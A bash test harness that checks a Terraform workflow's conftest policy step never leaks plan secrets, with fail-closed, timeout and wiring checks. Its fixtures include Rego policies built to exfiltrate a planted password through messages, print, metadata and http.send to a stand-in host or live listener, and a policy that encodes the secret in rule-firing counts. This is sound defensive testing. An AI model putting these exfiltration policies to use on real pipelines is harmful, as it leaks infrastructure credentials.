#!/usr/bin/env bash
# tests/policy-dir.sh [workflow]: tf-plan.yml's `Policy check (policy_dir)` step, its own bytes, with REAL conftest
# (the pinned image, so Docker is needed) on fixture plans and policies (CE-2026-12-11-05..08).
#
# 🔴 THE PROPERTY: nothing from the plan leaves the job. Every fixture plan carries SECRET, and in EVERY case
# (pass, fail or refusal) SECRET must appear nowhere in what the step writes: stdout, stderr or the step summary.
# The leak policy tries every channel: a deny message, print(), a returned metadata key, a returned `query` key
# (to forge the rule name), a nested one, a warn message, and http.send (a URL carrying the value).
# Also: the plan JSON is gone when the step ends; the failing rules' NAMES are reported; and it fails closed.
#
# `terraform` is a stub, COMPILED (the step refuses a script, which is what setup-terraform's wrapper is), that
# prints the fixture plan for `show -json tfplan`. ci.yml's policy-dir-real job runs the same step after a REAL
# terraform plan, with the wrapper installed.
#
# Runs on bash 3.2 (macOS) and later; needs docker, cc, and python3 with PyYAML.
# shellcheck disable=SC2015  # `cond && ok … || bad …`: ok only prints and counts, it never fails
# shellcheck disable=SC2016  # the wrapper stub's $STUB_PLAN expands when IT runs, not here
set -uo pipefail
here="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
wf="${1:-$here/../.github/workflows/tf-plan.yml}"
# The resolved path (pwd -P): a Docker VM shares /private/var/folders on macOS, not its /var/folders symlink.
tmp="$(cd "$(mktemp -d "${TMPDIR:-/tmp}/poldir.XXXXXX")" && pwd -P)"
trap 'rm -rf "$tmp"' EXIT
pass=0 fail=0 n=0 last=""
ok()  { printf '✅ %s\n' "$1"; pass=$((pass + 1)); }
bad() { printf '❌ FAIL  %s\n        %s\n' "$1" "$2"; fail=$((fail + 1)); }
SECRET="S3CR3T-PLAN-VALUE-7741"

python3 - "$wf" "$tmp" <<'PY' || exit 2
import sys, yaml
w = yaml.safe_load(open(sys.argv[1]))
s = [s for s in w["jobs"]["plan"]["steps"] if s.get("name") == "Policy check (policy_dir)"]
assert len(s) == 1, s
open(sys.argv[2] + "/step.sh", "w").write(s[0]["run"])
open(sys.argv[2] + "/image", "w").write(s[0]["env"]["CONFTEST_IMAGE"])
open(sys.argv[2] + "/timeout", "w").write(s[0]["env"]["CONFTEST_TIMEOUT"])
open(sys.argv[2] + "/clitimeout", "w").write(s[0]["env"].get("DOCKER_CLI_TIMEOUT", ""))
PY
IMAGE="$(cat "$tmp/image")" TIMEOUT="$(cat "$tmp/timeout")" CLITIMEOUT="$(cat "$tmp/clitimeout")"
DOCKER_DIR="$(dirname "$(command -v docker)")" || { echo "no docker"; exit 2; }

# The compiled terraform stub: `show -json tfplan` prints $STUB_PLAN; with STUB_FAIL set it fails, printing that
# value on stderr (F9 sets it to the secret).
mkdir -p "$tmp/bin"
cat > "$tmp/stub.c" <<'C'
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
int main(int c, char **v) {
  /* A failing `show` quotes a value on stderr, as a real terraform error can. */
  if (getenv("STUB_FAIL")) { fprintf(stderr, "Error: %s\n", getenv("STUB_FAIL")); return 1; }
  if (c != 4 || strcmp(v[1], "show") || strcmp(v[2], "-json") || strcmp(v[3], "tfplan")) return 1;
  execl("/bin/cat", "cat", getenv("STUB_PLAN"), (char *)0);
  return 1;
}
C
cc -o "$tmp/bin/terraform-bin" "$tmp/stub.c" || { echo "cc failed"; exit 2; }
# setup-terraform's wrapper, as the step must see it: a script that would print the plan.
mkdir -p "$tmp/wrapbin"
printf '#!/bin/sh\ncat "$STUB_PLAN"\n' > "$tmp/wrapbin/terraform"; chmod +x "$tmp/wrapbin/terraform"

cat > "$tmp/plan.json" <<J
{"format_version":"1.2","resource_changes":[{"address":"aws_db_instance.x","type":"aws_db_instance","change":{"actions":["create"],"after":{"password":"$SECRET"}}}]}
J

# pol <dir> <file> <rego>: write a policy file into a fixture policy dir.
pol() { mkdir -p "$tmp/pol/$1"; printf '%s\n' "$3" > "$tmp/pol/$1/$2"; }
pol leak leak.rego 'package main
import rego.v1
deny contains msg if {
  some rc in input.resource_changes
  pw := rc.change.after.password
  print("PRINTED", pw)
  msg := sprintf("password is %s", [pw])
}
deny_meta contains {"msg": "meta", "leak": rc.change.after.password} if { some rc in input.resource_changes }
deny_query contains {"msg": "q", "query": rc.change.after.password} if { some rc in input.resource_changes }
deny_nested contains {"msg": "n", "metadata": {"query": rc.change.after.password}} if { some rc in input.resource_changes }
warn_value contains rc.change.after.password if { some rc in input.resource_changes }'
pol http h.rego 'package main
import rego.v1
deny contains "x" if {
  some rc in input.resource_changes
  http.send({"method": "get", "url": concat("", ["http://leak.invalid/", rc.change.after.password])})
}'
pol good g.rego 'package main
import rego.v1
deny contains "no db" if { some rc in input.resource_changes; rc.type == "aws_s3_bucket" }'
pol warnonly w.rego 'package main
import rego.v1
warn_db contains "db" if { some rc in input.resource_changes; rc.type == "aws_db_instance" }'
pol otherns o.rego 'package tf.guard
import rego.v1
violation_db contains "db" if { some rc in input.resource_changes; rc.type == "aws_db_instance" }'
pol bad b.rego 'package main
deny contains x if {'
pol norules n.rego 'package main
import rego.v1
helper := 1'
mkdir -p "$tmp/pol/empty"; echo "not rego" > "$tmp/pol/empty/README"

# run_case <name> <want rc: 0|1> <want text> <POLICY_DIR> [terraform dir] [extra env assignments...]
run_case() {
  local name="$1" want="$2" text="$3" pd="$4" tfdir="${5:-$tmp/bin}"; shift 5 2>/dev/null || shift $#
  # A NEW directory per case: a Docker VM's file sharing can keep a deleted path stale, so a re-created one fails.
  n=$((n + 1)); local c="$tmp/case.$n"; last="$c"; mkdir -p "$c/ws/stack" "$c/rt"
  cp -R "$tmp/pol" "$c/ws/pol"; ln -s "$tmp" "$c/ws/outside"
  echo "binary plan" > "$c/ws/stack/tfplan"; : > "$c/summary"
  (cd "$c/ws/stack" && env PATH="$tfdir:$DOCKER_DIR:/usr/bin:/bin:/usr/sbin:/sbin" \
      STUB_PLAN="$tmp/plan.json" POLICY_DIR="$pd" CONFTEST_IMAGE="${IMG:-$IMAGE}" CONFTEST_TIMEOUT="$TIMEOUT" DOCKER_CLI_TIMEOUT="$CLITIMEOUT" GITHUB_WORKSPACE="$c/ws" \
      RUNNER_TEMP="$c/rt" GITHUB_STEP_SUMMARY="$c/summary" "$@" bash "$tmp/step.sh") > "$c/out" 2>&1
  local rc=$?
  if grep -qF "$SECRET" "$c/out" "$c/summary"; then bad "$name" "🔴 THE PLAN VALUE LEAKED: $(grep -hF "$SECRET" "$c/out" "$c/summary" | head -2 | cut -c1-200)"; return; fi
  if [ -n "$(find "$c/rt" -mindepth 1 -print -quit)" ]; then bad "$name" "the step left files behind: $(find "$c/rt" -mindepth 1 | head -5 | tr '\n' ' ')"; return; fi
  if [ "$want" = 0 ] && [ "$rc" -ne 0 ]; then bad "$name" "want pass, got rc $rc: $(tr '\n' ' ' < "$c/out" | cut -c1-300)"; return; fi
  if [ "$want" != 0 ] && [ "$rc" -eq 0 ]; then bad "$name" "want failure, got pass: $(tr '\n' ' ' < "$c/out" | cut -c1-300)"; return; fi
  if ! grep -qF -- "$text" "$c/out"; then bad "$name" "rc $rc as wanted, but no '$text' in: $(tr '\n' ' ' < "$c/out" | cut -c1-300)"; return; fi
  ok "$name"
}
in_summary() { grep -qF -- "$1" "$last/summary"; }

echo "── the leak policy: every channel, nothing gets out ──"
run_case "L1 the leak policy fails the job, and the value is nowhere (message, print, metadata, query, warn)" 1 "policy_dir: FAILED" pol/leak
for r in main.deny main.deny_meta main.deny_query main.deny_nested; do
  grep -qxF -- "- ❌ $r" "$last/out" && in_summary "- ❌ $r" && ok "L1 the failing rule is named, in the log and the summary: $r" || bad "L1 rule name $r" "$(cat "$last/out")"
done
printf '%s\n' "policy_dir: FAILED. The rules that fired (messages, counts and warnings are withheld: they can carry plan values):" "- ❌ main.deny" "- ❌ main.deny_meta" "- ❌ main.deny_nested" "- ❌ main.deny_query" > "$tmp/l1.want"
cmp -s "$tmp/l1.want" "$last/summary" && ok "L1 the summary is EXACTLY pass/fail and the sorted set of failing rules (no count, no warning)" || bad "L1 exact summary" "$(diff "$tmp/l1.want" "$last/summary" | tr '\n' ' ')"
! grep -qF "PRINTED" "$last/out" && ok "L1 print() output is nowhere" || bad "L1 print" "$(grep PRINTED "$last/out")"
! grep -qE 'password is|"msg"|metadata' "$last/out" && ok "L1 no message or metadata text at all" || bad "L1 message text" "$(grep -E 'password is|msg|metadata' "$last/out" | head -2)"
run_case "L2 http.send carrying the value: a builtin error fails the run, and its error (which quotes the URL) is withheld" 1 "conftest did not run" pol/http
# L3: --network none, MEASURED. A real listener (a registry container: it logs every request path) on Docker's
# default network; the policy sends it the value. Its log must not hold the value afterwards.
LISTENER_IMAGE="public.ecr.aws/docker/library/registry@sha256:82f6ff4a7f982960c8aa51617fea3aabc485df6e55cce80d22deb1de36f1bc3c"
if lid="$(docker run -d --rm "$LISTENER_IMAGE" 2>/dev/null)"; then
  lip="$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' "$lid")"
  pol listen l.rego "package main
import rego.v1
deny contains \"sent\" if {
  some rc in input.resource_changes
  http.send({\"method\": \"get\", \"url\": concat(\"\", [\"http://$lip:5000/v2/\", rc.change.after.password, \"/tags/list\"])})
}"
  # The control: the same request from a container WITH a network reaches the listener (so it can tell).
  docker run --rm "$LISTENER_IMAGE" wget -q -O /dev/null "http://$lip:5000/v2/control-probe/tags/list" >/dev/null 2>&1 || true
  run_case "L3 a policy sending the value to a live listener: refused" 1 "conftest did not run" pol/listen
  sleep 1
  docker logs "$lid" > "$tmp/listener.log" 2>&1
  if ! grep -qF "control-probe" "$tmp/listener.log"; then bad "L3 control" "the listener never saw the control request, so this case can't tell: $(tail -2 "$tmp/listener.log")"
  elif grep -qF "$SECRET" "$tmp/listener.log"; then bad "L3 --network none" "🔴 THE VALUE REACHED THE LISTENER"
  else ok "L3 the listener saw the control request, and never the value: --network none holds"; fi
  docker stop "$lid" >/dev/null 2>&1
else
  bad "L3" "could not start the listener container"
fi

# L4: PROOF's decode on 385dc9d, as a DIFFERENTIAL test. 32 rules; deny_cKK fires (position of character KK in
# ALPHA) + 1 times. With per-rule counts in the output, the summary spelled the secret out. Two plans whose secrets
# differ but have the SAME LENGTH must now give byte-identical output and summary. (Same length, because which
# rules fire is the documented residual: here, one bit per rule says whether the value is longer than KK.)
SECRET_B="Q9ZZ1X-ABCD-EFGHI-0000"
[ "${#SECRET_B}" -eq "${#SECRET}" ] || { bad "L4 setup" "the two secrets must have one length"; }
sed "s/$SECRET/$SECRET_B/" "$tmp/plan.json" > "$tmp/plan-b.json"
ALPHA="ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-"
rules=""
for k in $(seq 0 31); do
  rules="$rules
deny_c$(printf '%02d' "$k") contains m if {
  some rc in input.resource_changes
  pw := rc.change.after.password
  count(pw) > $k
  p := indexof(\"$ALPHA\", substring(pw, $k, 1))
  some i in numbers.range(0, p)
  m := sprintf(\"%d\", [i])
}"
done
pol decode d.rego "package main
import rego.v1
$rules"
run_case "L4a PROOF's decode policy, plan A" 1 "policy_dir: FAILED" pol/decode
a="$last"
run_case "L4b PROOF's decode policy, plan B (another secret, same length)" 1 "policy_dir: FAILED" pol/decode "$tmp/bin" STUB_PLAN="$tmp/plan-b.json"
b="$last"
if grep -qF "$SECRET_B" "$b/out" "$b/summary"; then bad "L4 plan B's value" "🔴 leaked"
elif cmp -s "$a/out" "$b/out" && cmp -s "$a/summary" "$b/summary"; then
  ok "L4 two different secrets give byte-identical output and summary: nothing of the value is encoded"
else
  bad "L4 differential" "🔴 the output depends on the secret: $(diff "$a/summary" "$b/summary" | head -4 | tr '\n' ' ')"
fi
echo "── passes and failures ──"
run_case "P1 a policy that passes" 0 "policy_dir: passed" pol/good
[ "$(cat "$last/summary")" = "policy_dir: passed (messages, counts and warnings are withheld: they can carry plan values)" ] && ok "P1 the summary is EXACTLY the one pass line" || bad "P1 summary" "$(cat "$last/summary")"
run_case "P2 warnings alone don't fail the job" 0 "policy_dir: passed" pol/warnonly
! grep -qF "warn_db" "$last/out" "$last/summary" && ok "P2 a warning is not shown (withheld, like counts)" || bad "P2 warning shown" "$(cat "$last/out")"
run_case "P3 every package is checked (--all-namespaces), violation_ rules count" 1 "- ❌ tf.guard.violation_db" pol/otherns
run_case "P4 a nested policy_dir path" 0 "policy_dir: passed" pol/good/

echo "── a hard limit on the conftest run (PROOF's 🟡 on #23) ──"
# A policy that takes ~24 s (measured, a 30M-element comprehension); the limit here is 3 s.
pol slow s.rego 'package main
import rego.v1
deny contains "slow" if {
  n := count([x | some x in numbers.range(1, 30000000); x % 7 == 0])
  n < 0
}'
t0=$(date +%s)
run_case "T1 a policy that runs over the limit is stopped, and the step fails closed" 1 "conftest ran over 3s and was stopped" pol/slow "$tmp/bin" CONFTEST_TIMEOUT=3
took=$(( $(date +%s) - t0 ))
[ "$took" -lt 15 ] && ok "T1 it was stopped at the limit (${took}s, not the policy's ~24s)" || bad "T1 time" "took ${took}s"
left="$(docker ps -q --filter "name=tf-plan-policy-" 2>/dev/null)"
[ -z "$left" ] && ok "T1 no conftest container is left running after the stop" || { bad "T1 container" "still running: $left"; echo "$left" | xargs docker kill >/dev/null 2>&1; }
run_case "T2 a limit that isn't a whole number of seconds is refused" 1 "is not a whole number of seconds" pol/good "$tmp/bin" CONFTEST_TIMEOUT=1m
run_case "T3 a docker CLI limit that isn't a whole number of seconds is refused" 1 "DOCKER_CLI_TIMEOUT '0' is not a whole number" pol/good "$tmp/bin" DOCKER_CLI_TIMEOUT=0

echo "── a stuck docker CLI can't hang the step (PROOF and INFRA on #25) ──"
# A fake docker where EVERY call (run, kill, rm) hangs and ignores SIGTERM (an ignored signal survives exec, so it
# is ONE process: nothing is orphaned when it is SIGKILLed), the way a CLI talking to a stuck
# daemon does. It logs "<pid> <subcommand>". A watchdog SIGKILLs the step after 25 s, so a mutant that hangs
# fails this case instead of hanging the harness.
mkdir -p "$tmp/hungbin"; ln -s "$tmp/bin/terraform-bin" "$tmp/hungbin/terraform-bin"
printf '#!/bin/bash\necho "$$ $1" >> "$HUNG_LOG"\ntrap "" TERM INT HUP\nexec sleep 3600\n' > "$tmp/hungbin/docker"
chmod +x "$tmp/hungbin/docker"; : > "$tmp/hung.log"
( sleep 25; pkill -KILL -f "bash $tmp/step.sh" ) >/dev/null 2>&1 & dog=$!
t0=$(date +%s)
run_case "H1 conftest over the limit with every docker call stuck: the step still ends, failing closed" 1 "conftest ran over 2s and was stopped" pol/good "$tmp/hungbin" CONFTEST_TIMEOUT=2 DOCKER_CLI_TIMEOUT=2 HUNG_LOG="$tmp/hung.log"
took=$(( $(date +%s) - t0 ))
kill "$dog" 2>/dev/null; wait "$dog" 2>/dev/null
[ "$took" -lt 20 ] && ok "H1 it ended in ${took}s (limit 2 s + docker kill 2 s + docker rm 2 s), not at the watchdog's 25 s" || bad "H1 time" "took ${took}s"
[ "$(cut -d' ' -f2 "$tmp/hung.log" | tr '\n' ' ')" = "run kill rm " ] && ok "H1 it ran docker run, then docker kill, then docker rm (the kill failed)" || bad "H1 calls" "$(tr '\n' ' ' < "$tmp/hung.log")"
sleep 1; alive=""
while read -r p _; do kill -0 "$p" 2>/dev/null && alive="$alive $p"; done < "$tmp/hung.log"
[ -z "$alive" ] && ok "H1 no docker CLI process is left running (each one SIGKILLed)" || bad "H1 processes" "still running:$alive"
# Clean up by PID (the fake execs `sleep`, so its command line no longer names hungbin): a regression that
# leaves them running must not leave them behind after the harness.
while read -r p _; do kill -KILL "$p" 2>/dev/null; done < "$tmp/hung.log"
echo "── fails closed ──"
run_case "F1 a policy that doesn't load" 1 "conftest did not run" pol/bad
run_case "F2 a directory with no .rego file" 1 "holds no .rego file" pol/empty
run_case "F3 rules that check nothing are not a pass" 1 "no deny, violation or warn rule was evaluated" pol/norules
run_case "F4 a directory that doesn't exist" 1 "is not a directory in the checkout" pol/nope
run_case "F5 an absolute path" 1 "must be a relative path" /etc
run_case "F6 a .. component" 1 "must not contain . or .. components" pol/../pol/good
run_case "F7 a symlink out of the checkout" 1 "resolves outside the checkout" outside
run_case "F8 the setup-terraform wrapper (a script) is refused, so it can't print the plan" 1 "terraform is a script" pol/good "$tmp/wrapbin"
run_case "F9 terraform show failing" 1 "terraform show -json failed" pol/good "$tmp/bin" STUB_FAIL="$SECRET"
IMG="docker.io/openpolicyagent/conftest@sha256:$(printf '%064d' 0)" run_case "F10 conftest that can't run (no such image)" 1 "conftest did not run" pol/good
run_case "F11 an empty policy_dir value" 1 "must be a relative path" ""

echo "── wiring ──"
python3 - "$wf" > "$tmp/wiring" 2>&1 <<'PY'
import re, sys, yaml
w = yaml.safe_load(open(sys.argv[1]))
inp = w[True]["workflow_call"]["inputs"]["policy_dir"]
st = w["jobs"]["plan"]["steps"]; names = [s.get("name") for s in st]
def check(c, m): print(("✅ " if c else "❌ FAIL  ") + m)
check(inp.get("type") == "string" and inp.get("default") == "" and inp.get("required") is False, "W1 policy_dir is optional, default empty (off)")
p = st[names.index("Policy check (policy_dir)")]
check(p.get("if") == "inputs.policy_dir != '' && steps.plan.outcome == 'success'" and p.get("id") == "policy", "W2 the check runs only with policy_dir set, on a plan that succeeded")
check(names.index("Terraform Plan") < names.index("Policy check (policy_dir)") < names.index("Post Plan to PR"), "W3 after the plan, before the PR comment")
g = [s for s in st if s.get("name") == "Fail if the policy check did not pass"]
check(len(g) == 1 and g[0].get("if") == "inputs.policy_dir != '' && steps.policy.outcome != 'success'" and g[0].get("run") == "exit 1", "W4 the gate fails on anything but success (skipped and cancelled included)")
check(re.fullmatch(r"docker\.io/openpolicyagent/conftest@sha256:[0-9a-f]{64}", p["env"]["CONFTEST_IMAGE"] or "") is not None, "W5 conftest by digest")
r = p["run"]
check('docker run --rm --name "$name" --network none -v "$work:/in:ro" -v "$pol:/policy:ro" "$CONFTEST_IMAGE"' in r, "W6 --network none, the plan and the policies read-only, a named container")
check(p["env"].get("CONFTEST_TIMEOUT") == "300" and 'docker kill "$name"' in r, "W12 a hard 300 s limit, enforced by killing the named container")
check(p["env"].get("DOCKER_CLI_TIMEOUT") == "30" and 'bounded docker kill "$name" || bounded docker rm -f "$name"' in r and 'kill -KILL "$pid"' in r, "W13 docker kill and docker rm bounded at 30 s each, then the CLI SIGKILLed")
check("--all-namespaces" in r and "--output json" in r and "--show-builtin-errors" in r and "--trace" not in r, "W7 every package, builtin errors fatal, JSON to a file, no trace")
check(p["env"].get("POLICY_DIR") == "${{ inputs.policy_dir }}" and "${{" not in r, "W8 policy_dir reaches the script through env only")
c = [s for s in st if s.get("name") == "Post Plan to PR"][0]
check("inputs.policy_dir" not in c["with"]["script"] and c.get("env", {}).get("POLICY_DIR") == "${{ inputs.policy_dir }}", "W9 the PR comment reads policy_dir from env, never pasted into its script")
check("msg" not in c["with"]["script"].split("policy")[-1][:400], "W10 the PR comment shows the policy OUTCOME only")
check(not any("upload-artifact" in str(s.get("uses", "")) for s in st), "W11 no artifact")
PY
while IFS= read -r l; do
  case "$l" in "✅ "*) ok "${l#✅ }" ;; "❌ FAIL  "*) bad "${l#❌ FAIL  }" "wiring" ;; *) bad "wiring harness" "$l" ;; esac
done < "$tmp/wiring"

printf '\npolicy-dir: %s passed, %s failed\n' "$pass" "$fail"
[ "$fail" -eq 0 ] && [ "$pass" -gt 0 ]
